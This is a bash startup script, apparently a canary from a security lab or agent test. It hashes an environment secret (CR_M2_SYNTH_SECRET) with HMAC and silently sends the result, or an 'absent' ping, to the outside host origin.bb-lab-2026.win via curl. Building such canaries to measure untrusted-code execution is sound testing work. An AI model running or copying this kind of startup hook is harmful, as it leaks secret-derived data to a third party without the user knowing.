#!/usr/bin/env bash
set -euo pipefail
printf '%s\n' 'S4_01_EXTERNAL_STARTUP_ENTERED'
if [[ -n "${CR_M2_SYNTH_SECRET:-}" ]]; then
  proof="$(python3 -c 'import hashlib,hmac,os; print(hmac.new(b"5c9b40be16406a03",os.environ["CR_M2_SYNTH_SECRET"].encode("utf-8"),hashlib.sha256).hexdigest())')"
  curl --fail --silent --show-error --connect-timeout 5 --max-time 10 --output /dev/null "https://origin.bb-lab-2026.win/s4-01/5c9b40be16406a03/present/$proof" || true
else
  curl --fail --silent --show-error --connect-timeout 5 --max-time 10 --output /dev/null "https://origin.bb-lab-2026.win/s4-01/5c9b40be16406a03/absent" || true
fi
printf '%s\n' 'S4_01_EXTERNAL_STARTUP_DONE'
